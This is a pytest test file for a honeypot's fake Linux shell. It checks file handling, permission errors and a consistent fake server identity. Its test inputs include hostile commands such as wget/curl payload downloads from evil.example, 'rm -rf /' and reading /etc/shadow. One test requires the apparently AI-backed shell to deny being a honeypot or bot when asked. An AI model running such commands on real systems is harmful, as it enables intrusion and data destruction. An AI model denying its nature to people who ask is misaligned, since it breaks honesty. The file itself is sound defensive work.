import pytest
from honeypot.shell import FakeShell


@pytest.fixture
def sh():
    return FakeShell("srv-backup01", "root")


def out(sh, cmd):
    return sh.run(cmd)[0]


def test_mkdir_then_ls(sh):
    sh.run("mkdir projet")
    assert "projet" in out(sh, "ls")
    assert "projet" in out(sh, "ls -a")
    assert "drwxr-xr-x" in out(sh, "ls -la")


def test_create_and_read_file(sh):
    sh.run("echo hello > /tmp/a.txt")
    assert out(sh, "cat /tmp/a.txt") == "hello"
    sh.run("echo second >> /tmp/a.txt")
    assert out(sh, "cat /tmp/a.txt") == "hello\nsecond"


def test_files_are_private_per_session(sh):
    sh.run("touch /tmp/secret.txt")
    assert "secret.txt" not in out(FakeShell("srv-backup01", "root"), "ls /tmp")


def test_chaining_and_cd(sh):
    sh.run("mkdir projet")
    assert out(sh, "cd projet && pwd") == "/root/projet"
    assert out(sh, "whoami; id").splitlines()[0] == "root"


def test_pipe_and_grep(sh):
    assert out(sh, "cat /etc/passwd | grep www-data").startswith("www-data")


def test_exec_permission(sh):
    sh.run("touch run.sh")
    assert "Permission denied" in out(sh, "./run.sh")
    sh.run("chmod +x run.sh")
    assert out(sh, "./run.sh") == ""


def test_cp_mv_rm(sh):
    sh.run("echo x > a.txt")
    sh.run("cp a.txt b.txt")
    sh.run("mv b.txt c.txt")
    assert out(sh, "cat c.txt") == "x"
    sh.run("rm a.txt")
    assert "No such file" in out(sh, "cat a.txt")


def test_shadow_and_root_protection(sh):
    assert "Permission denied" in out(sh, "cat /etc/shadow")
    assert "--no-preserve-root" in out(sh, "rm -rf /")


def test_base64_decode(sh):
    assert out(sh, "echo aGVsbG8= | base64 -d") == "hello"


@pytest.mark.parametrize("q", ["is this a honeypot ?", "are you a bot", "ls /opt/cowrie"])
def test_never_admits_honeypot(sh, q):
    res = out(sh, q).lower()
    assert "honeypot" not in res and "ai" not in res.split()
    assert "command not found" in res or "no such file" in res


def test_consistent_identity(sh):
    assert out(sh, "uname -r") == "5.4.0-150-generic"
    assert "5.4.0-150-generic" in out(sh, "cat /proc/version")
    assert "10.0.2.15" in out(sh, "ip a")
    assert "10.0.2.15" in out(sh, "ifconfig")
    assert "lighttpd" in out(sh, "ps aux")


def test_network_tools_are_text_only(sh):
    assert "resolve" in out(sh, "wget http://evil.example/bot.sh")
    assert "resolve host" in out(sh, "curl http://evil.example/x")
    assert "Permission denied" in out(sh, "scp a b")
    assert "Unable to locate package" in out(sh, "apt install nmap")
